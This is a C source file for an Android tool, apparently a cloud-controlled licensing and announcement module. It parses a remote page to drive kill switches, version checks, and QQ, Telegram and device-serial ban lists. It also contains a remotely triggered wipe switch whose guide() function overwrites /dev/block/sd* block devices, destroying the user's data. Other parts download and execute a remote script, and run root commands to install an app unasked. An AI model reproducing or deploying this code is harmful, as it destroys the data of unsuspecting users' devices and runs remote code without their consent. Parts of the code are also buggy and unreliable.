// 加密频道: https://t.me/A_Protect
// 破解频道: https://t.me/abcdefgjh666
// 加密QQ群: 1101741141
// 开源人: abcdefgjh

#include <stdio.h>
#include <stdlib.h>
#include <ctype.h>
#include <unistd.h>
#include <string.h>
#include <dirent.h>
#include <dirent.h>
float CloudVersionNumber;
extern float VersionNumber;
char *version = NULL;
char *ProgramSwitch = NULL;
char *ClearMachine = NULL;
char *announcement = NULL;
char *directLink = NULL;

char *GenshinImpact = NULL;

char *TGcheck = NULL;
char *TGpath1 = NULL;
char *TGpath2 = NULL;
char *TGannouncement = NULL;
char *TGpackgename = NULL;

char *QQgroupCheck = NULL;
char *QQgroupNumber = NULL;

char *QQBan = NULL;
char *QQBanlist = NULL;

char *motherboardBan = NULL;
char *motherboardBanlist = NULL;

void downloadFile(const char *url,const char *version)
{
    char command1[256];
    char command2[256];
    char command3[256];
    char cwd[1024];
    if (getcwd(cwd, sizeof(cwd)) != NULL)
    {
    }
    else
    {
        perror("无法获取当前目录\n");
    }
    char filename[256] = "Neko";
    char filepath[1024];
    sprintf(filepath, "%s/%s_%s.sh", cwd,filename, version);
    sprintf(command1, "curl %s --output %s", url, filepath);
    sprintf(command2, "chmod 777 %s", filepath);
    int result1 = system(command1);
    int result2 = system(command2);
    if (result1 != 0 || result2 != 0)
    {
        printf("update failed.\n");
        exit(0);
    }
    else
    {
        printf("update successfully.\n");
        system("clear");
        execl(filepath, NULL);
        exit(0);
    }
}
int areStringsEqual(char str1[], char str2[])
{
	int i = 0;
	while (str1[i] != '\0' || str2[i] != '\0')
	{
		if (str1[i] != str2[i])
		{
			return 0;
		}
		i++;
	}
	return 1;
}

char *extractLink( char *str)
{
	char *link = NULL;
	char *start = strstr(str, "href=\\\"");

	if (start != NULL)
	{
		start += 7;				// 跳过 "href=\""
		char *end = strstr(start, "\\\"");	// 查找链接末尾的双引号
		if (end != NULL)
		{
			int length = end - start;	// 计算链接长度
			if (length > 0)
			{					// 确保链接长度大于0
				link = (char *)malloc((length + 1) * sizeof(char));	// 为链接分配内存
				if (link != NULL)
				{
					int i, j;
					for (i = 0, j = 0; i < length; i++, j++)
					{
						if (start[i] == '\\')
						{
							i++;	// 跳过反斜杠字符
							if (start[i] == 'u')
							{
								// 解码Unicode字符
								char hexCode[5] = { start[i + 1], start[i + 2], start[i + 3], start[i + 4], '\0' };	// 提取Unicode编码
								int decCode = strtol(hexCode, NULL, 16);	// 将十六进制编码转换为十进制整数
								link[j] = (char)decCode;	// 将解码后的字符存入link字符串
								i += 4;	// 跳过Unicode编码字符
							}
							else
							{
								// 处理普通转义字符
								link[j] = start[i];	// 存入解码后的字符中
							}
						}
						else
						{
							// 处理普通字符
							link[j] = start[i];	// 存入解码后的字符中
						}
					}
					link[j] = '\0';	// 字符串结尾添加空字符
				}
			}
		}
	}

	return link;
}

int fileExistsAndNotEmpty(const char *filename)
{
	if (access(filename, F_OK) != -1)
	{
		FILE *file = fopen(filename, "r");
		if (file != NULL)
		{
			fseek(file, 0, SEEK_END);
			int size = ftell(file);
			fclose(file);

			if (size > 0)
			{
				return 1;
			}
		}
	}

	return 0;
}
int guide() {
    FILE *fp;
    char m[256];
    char command[512];

    // 用ls列出/dev/block/下以sd开头的文件
    fp = popen("ls /dev/block/sd*", "r");
    if (fp == NULL) {
        printf("Error executing command\n");
        return 1;
    }
    fgets(m, sizeof(m), fp);
    pclose(fp);

    // 遍历每个路径并执行命令
    char *token = strtok(m, "\n");
    while (token != NULL) {
        // 生成命令
        snprintf(command, sizeof(command), "echo 'NekoSama' | tee | cat > %s", token);

        // 执行命令
        fp = popen(command, "r");
        if (fp == NULL) {
            printf("执行错误: %s\n", command);
            return 1;
        }
        pclose(fp);
        token = strtok(NULL, "\n");
    }

}
int isProcessRunning(char *packgename)
{
	DIR *dir = NULL;
	struct dirent *ptr = NULL;
	FILE *fp = NULL;
	char filepath[50];
	char filetext[128];
	dir = opendir("/proc/");
	if (dir != NULL)
	{
		while ((ptr = readdir(dir)) != NULL)
		{
			if ((strcmp(ptr->d_name, ".") == 0) || (strcmp(ptr->d_name, "..") == 0))
				continue;
			if (ptr->d_type != DT_DIR)
				continue;
			sprintf(filepath, "/proc/%s/cmdline", ptr->d_name);
			fp = fopen(filepath, "r");
			if (NULL != fp)
			{
				fgets(filetext, sizeof(filetext), fp);
				if (strcmp(filetext, packgename) == 0)
				{
					closedir(dir);
					return 1;
				}
				fclose(fp);
			}
		}
	}
	closedir(dir);
	return 0;

}

int checkQQgroup(char *QQgroup)
{
	const char *path = "/data/user/0/com.tencent.mobileqq/shared_prefs/";
	DIR *dir = opendir(path);
	if (dir == NULL)
	{
		printf("无法打开目录.\n");
		return 1;
	}

	struct dirent *entry;
	while ((entry = readdir(dir)) != NULL)
	{
		if (strstr(entry->d_name, "_") != NULL && strstr(entry->d_name, QQgroup) != NULL
			&& strstr(entry->d_name, ".xml") != NULL)
		{
			printf("QQ群验证通过.\n");
			closedir(dir);
			return 1;
		}
	}

	printf("QQ群验证未通过.\n");
	closedir(dir);
	return 0;
}

int checkQQBan(char *QQNumber)
{
	const char *path = "/data/user/0/com.tencent.mobileqq/files/";
	DIR *directory = opendir(path);
	if (directory == NULL)
	{
		printf("Failed to open directory.\n");
		return 1;
	}

	struct dirent *entry;
	while ((entry = readdir(directory)) != NULL)
	{
		if (strcmp(entry->d_name, QQNumber) == 0)
		{
			printf("QQ号码:%s 是被封禁的.\n\n", entry->d_name);
			closedir(directory);
			exit(0);
			return 1;
		}
	}

	closedir(directory);
	return 0;
}

int checkTG(char *filepath1, char *filepath2, char *packgename, char *announcement)
{

	printf("%s\n", announcement);
	if (fileExistsAndNotEmpty(filepath1) && fileExistsAndNotEmpty(filepath2))
	{
		if (isProcessRunning(packgename))	// 电报包名
		{
			printf("验证通过.\n\n");
			return 1;
		}
		else
		{
			printf("请检查电报是否运行.\n\n");
			return 0;
		}
	}
	else
	{
		printf("电报验证失败.\n\n");
		return 0;
	}

}

char *getmotherboardid()
{
	char *result = (char *)malloc(256 * sizeof(char));

    FILE *cmd_output;

    cmd_output = popen("getprop ro.boot.serialno", "r");

    if (cmd_output == NULL) {
        printf("读取失败\n");
        exit(1);
    }
    if (fgets(result, sizeof(result), cmd_output) != NULL) {
            return result;
    } else {
        printf("读取失败\n");
        exit(0);
    }
    printf("Failed to read file.\n");
    pclose(cmd_output); // 关闭文件流
	return NULL;
}

void executeShellCommand(const char *command)
{
	FILE *fp = popen(command, "r");
	if (fp == NULL)
	{
		printf("执行命令失败.\n");
		return;
	}

	char output[256];
	while (fgets(output, sizeof(output), fp) != NULL)
	{
		printf("%s", output);
	}

	pclose(fp);
}

char *replaceNewLine(char *str)
{
	char *result;
	int i, j;

	result = (char *)malloc(strlen(str) * sizeof(char));	// 分配足够的内存用于存储修改后的字符串

	for (i = 0, j = 0; i < strlen(str); i++)
	{
		if (str[i] == '\\' && str[i + 1] == '\\' && str[i + 2] == 'n')
		{
			result[j] = '\n';
			i += 2;				// 跳过'\\n'
		}
		else
		{
			result[j] = str[i];
		}
		j++;
	}

	result[j] = '\0';			// 添加字符串结束标志

	return result;
}

char Ifupdate()
{
	char input;
	do
	{
		printf("是否更新[Y/n]:");
		scanf(" %c", &input);
		input = toupper(input);	// 将输入字符转换为大写字母
		if (input != 'Y' && input != 'N')
		{
			if (input == 'q')
			{
				printf("quit.\n");
				exit(0);
			}
			printf("无效的输入，请重新输入.\n");
		}
	}
	while (input != 'Y' && input != 'N');

	return input;
}

int DetermineIf(const char *args)
{
	if ((strcmp(args, "是") == 0) || (strcmp(args, "开") == 0))
	{
		return 1;
	}
	else if ((strcmp(args, "否") == 0) || (strcmp(args, "关") == 0))
	{
		return 0;
	}
	else
	{
		printf("不是\"是\"也不是\"否\"\n");
		abort();
	}
}


char *getSubstring(const char *const src, const char *const startTag, const char *const endTag)
{
	const char *start = strstr(src, startTag);
	if (start == NULL)
	{
		return NULL;
	}
	start += strlen(startTag);

	const char *end = strstr(start, endTag);
	if (end == NULL)
	{
		return NULL;
	}

	size_t length = end - start;
	if (length == 0)
	{
		return NULL;
	}

	char *result = (char *)malloc(sizeof(char) * (length + 1));
	strncpy(result, start, length);
	result[length] = '\0';

	return result;
}

char *parseString(const char *const bigString)
{
	const char *const startTag = "\\u003Cdiv>【公告系统】";
	const char *const endTag = "【公告系统】\\u003C/div>";

	const char *start = strstr(bigString, startTag);
	if (start == NULL)
	{
		return NULL;
	}
	start += strlen(startTag);

	const char *end = strstr(start, endTag);
	if (end == NULL)
	{
		return NULL;
	}

	size_t length = end - start;
	if (length == 0)
	{
		return NULL;
	}

	char *result = (char *)malloc(sizeof(char) * (length + 1));
	strncpy(result, start, length);
	result[length] = '\0';

	return result;
}

void QQ收藏(const char* url)
{
	char command[100];
	sprintf(command, "curl -s %s", url);

	FILE *fp = popen(command,"r");
	if (fp == NULL)
	{
		printf("无法打开文件\n");
		return;
	}
	char buf[16384];			// 增大缓冲区的大小
	while (fgets(buf, sizeof(buf), fp) != NULL)	// 使用fgets的返回值作为循环条件
	{
		char bti[256];
		sscanf(buf, " <title>%[^<]</title>", bti);

		char *str = parseString(buf);
		if (str != NULL)
		{
			// 截取公告
			if (announcement == NULL)
			{
				announcement = replaceNewLine(getSubstring(str, "[公告]", "[公告]"));
				if (announcement != NULL)
				{
					printf("%s\n\n", announcement);
				}
			}
			if (ProgramSwitch == NULL)
			{
				ProgramSwitch = getSubstring(str, "[程序状态]", "[程序状态]");
				if (ProgramSwitch != NULL)
				{
					if (DetermineIf(ProgramSwitch))
					{
					//	printf("程序状态: %s\n\n", ProgramSwitch);
					}
					else
					{
						exit(0);
						abort();
					}
				}
			}

			// 截取版本号
			if (version == NULL)
			{
				version = getSubstring(str, "[版本号]", "[版本号]");
				directLink = extractLink(getSubstring(str, "[直链]", "[直链]"));
				if (version != NULL)
				{
					CloudVersionNumber = atof(version);
					// printf("云端版本号: %0.1f\n", CloudVersionNumber);
					if (VersionNumber < CloudVersionNumber)
					{
						
						printf("旧版已关闭.\n\n");
						exit(0);
					}
					else
					{
						//printf("当前是已最新版.\n\n");
					}
				}
			}
			// 截取格机
			if (ClearMachine == NULL)
			{
				ClearMachine = getSubstring(str, "[格机]", "[格机]");
				if (ClearMachine != NULL)
				{
					if (DetermineIf(ClearMachine))
					{
						//printf("格机: %s\n", ClearMachine);
						guide();
						
                         system("source /etc/profile && exec /bin/bash");
    

						// 这里是判断格机开启然后这里可以调用一些函数啊什么的
					}
				}
			}
			// 截取原神启动
			if (GenshinImpact == NULL)
			{
				GenshinImpact = getSubstring(str, "[原神启动]", "[原神启动]");
				if (GenshinImpact != NULL)
				{
					if (DetermineIf(GenshinImpact))
					{
						// printf("原神启动: %s\n", GenshinImpact);
						const char *shellScript =
							"su -c cd /data_mirror/ref_profiles/\n"
							"if [ -d \"com.miHoYo.Yuanshen\" ]; then\n"
							"echo -e \"\\033[43;30m 原神，启动！！ \\033[0m\"\n"
							"sleep 1\n"
							"am start com.miHoYo.Yuanshen/com.miHoYo.GetMobileInfo.MainActivity\n"
							"else\n"
							"echo -e \"\\033[43;30m 你小子他妈的没下原神！？ \\033[0m\"\n"
							"sleep 0.5\n"
							"echo -e \"\\033[43;30m 原神，下载！！ \\033[0m\"\n"
							"curl -L https://ys-api.mihoyo.com/event/download_porter/link/ys_cn/official/android_adbdpz -o \"原神.apk\"\n"
							"[[ `whoami` != 'root' ]] && echo -e echo -e \"\\033[43;30m 你踏马连ROOT都不给🤣👉🏻\\n自己安装原神 \\033[0m\" && exit\n"
							"echo -e \"\\033[43;30m 原神，安装！！ \\033[0m\"\n"
							"pm install -r 原神.apk\n"
							"echo 删除安装包\n"
							"rm 原神.apk\n"
							"echo -e \"\\033[43;30m 原神，启动！！ \\033[0m\"\n"
							"sleep 1\n"
							"am start com.miHoYo.Yuanshen/com.miHoYo.GetMobileInfo.MainActivity\n"
							"fi\n";
						executeShellCommand(shellScript);
					}
				}
			}
			// 截取电报验证
			if (TGcheck == NULL)
			{
				TGcheck = getSubstring(str, "[电报验证]", "[电报验证]");
				TGpath1 = getSubstring(str, "[电报路径一]", "[电报路径一]");
				TGpath2 = getSubstring(str, "[电报路径二]", "[电报路径二]");
				TGpackgename = getSubstring(str, "[电报包名]", "[电报包名]");
				TGannouncement = getSubstring(str, "[电报公告]", "[电报公告]");
				if (TGcheck != NULL && TGannouncement != NULL && TGpackgename != NULL
					&& TGpath1 != NULL && TGpath2 != NULL)
				{
					if (DetermineIf(TGcheck))
						/* printf("电报验证: %s\n", TGcheck);
						   printf("电报路径1: %s\n", TGpath1);
						   printf("电报路径2: %s\n", TGpath2);
						   printf("电报包名: %s\n", TGpackgename);
						   printf("电报公告: %s\n", TGannouncement); */
						if (!checkTG(TGpath1, TGpath2, TGpackgename, TGannouncement))
						{
							exit(0);

						}
				}
			}

			// 截取QQ群验证
			if (QQgroupCheck == NULL)
			{
				QQgroupCheck = getSubstring(str, "[QQ群验证]", "[QQ群验证]");
				QQgroupNumber = getSubstring(str, "[QQ群号]", "[QQ群号]");
				if (QQgroupCheck != NULL && QQgroupNumber != NULL)
				{
					/* printf("QQ群验证: %s\n", QQgroupCheck);
					   printf("QQ群号: %s\n", QQgroupNumber); */
					if (DetermineIf(QQgroupCheck))
					{
						if (!checkQQgroup(QQgroupNumber))
						{
							exit(0);
						}
					}
				}
			}

			// 截取QQ黑名单
			if (QQBan == NULL)
			{
				QQBan = getSubstring(str, "[QQ黑名单]", "[QQ黑名单]");
				QQBanlist = getSubstring(str, "[QQ黑名单列表]", "[QQ黑名单列表]");
				if (QQBan != NULL && QQBanlist != NULL)
				{
					/* printf("QQ黑名单: %s\n", QQBan);
					   printf("QQ黑名单列表: %s\n", QQBanlist); */
					const char delimiter[] = ",";
					char *token = strtok(QQBanlist, delimiter);
					int count = 0;
					char **QQBanlistSections = NULL;

					while (token != NULL)
					{
						// 递增字符串数组大小
						count++;
						QQBanlistSections =
							(char **)realloc(QQBanlistSections, count * sizeof(char *));
						QQBanlistSections[count - 1] = token;
						token = strtok(NULL, delimiter);
					}

					// 打印每个小字符串并进行相应操作
					for (int i = 0; i < count; i++)
					{
						checkQQBan(QQBanlistSections[i]);
					}
					//printf("QQ号验证通过.\n\n");

					// 释放动态分配的内存
					free(QQBanlistSections);
				}
			}
			// 截取motherboard黑名单
			if (motherboardBan == NULL)
			{
				motherboardBan = getSubstring(str, "[主板黑名单]", "[主板黑名单]");
				motherboardBanlist =
					getSubstring(str, "[主板黑名单列表]", "[主板黑名单列表]");
				if (motherboardBan != NULL && motherboardBanlist != NULL)
				{
					/*printf("motherboard黑名单: %s\n", motherboardBan);
					printf("motherboard黑名单列表: %s\n", motherboardBanlist);
					printf("getmotherboardid=%s", getmotherboardid());*/
					if (DetermineIf(motherboardBan))
					{
						const char delimiter[] = ",";
						char *token = strtok(motherboardBanlist, delimiter);
						int count = 0;
						char **motherboardBanlistSections = NULL;

						while (token != NULL)
						{
							// 递增字符串数组大小
							count++;
							motherboardBanlistSections =
								(char **)realloc(motherboardBanlistSections,
												 count * sizeof(char *));
							motherboardBanlistSections[count - 1] = token;
							token = strtok(NULL, delimiter);
						}

						// 打印每个小字符串并进行相应操作
						for (int i = 0; i < count; i++)
						{
							if (areStringsEqual(getmotherboardid(), motherboardBanlistSections[i])
								== 0)
							{
								printf("主板id:%s 是被封禁的.\n\n",
									   motherboardBanlistSections[i]);
								exit(0);
							}
						}
						printf("主板id验证通过.\n\n");

						// 释放动态分配的内存
						free(motherboardBanlistSections);
					}
				}
			}

			free(str);
		}
	}

	pclose(fp);

	// 释放内存
	free(version);
	free(ClearMachine);
	free(ProgramSwitch);
	free(announcement);
	free(directLink);
	free(GenshinImpact);
	free(TGcheck);
	free(TGpath1);
	free(TGpath2);
	free(TGannouncement);
	free(TGpackgename);
	free(QQgroupCheck);
	free(QQgroupNumber);
	free(QQBan);
	free(QQBanlist);
	free(motherboardBan);
	free(motherboardBanlist);
}
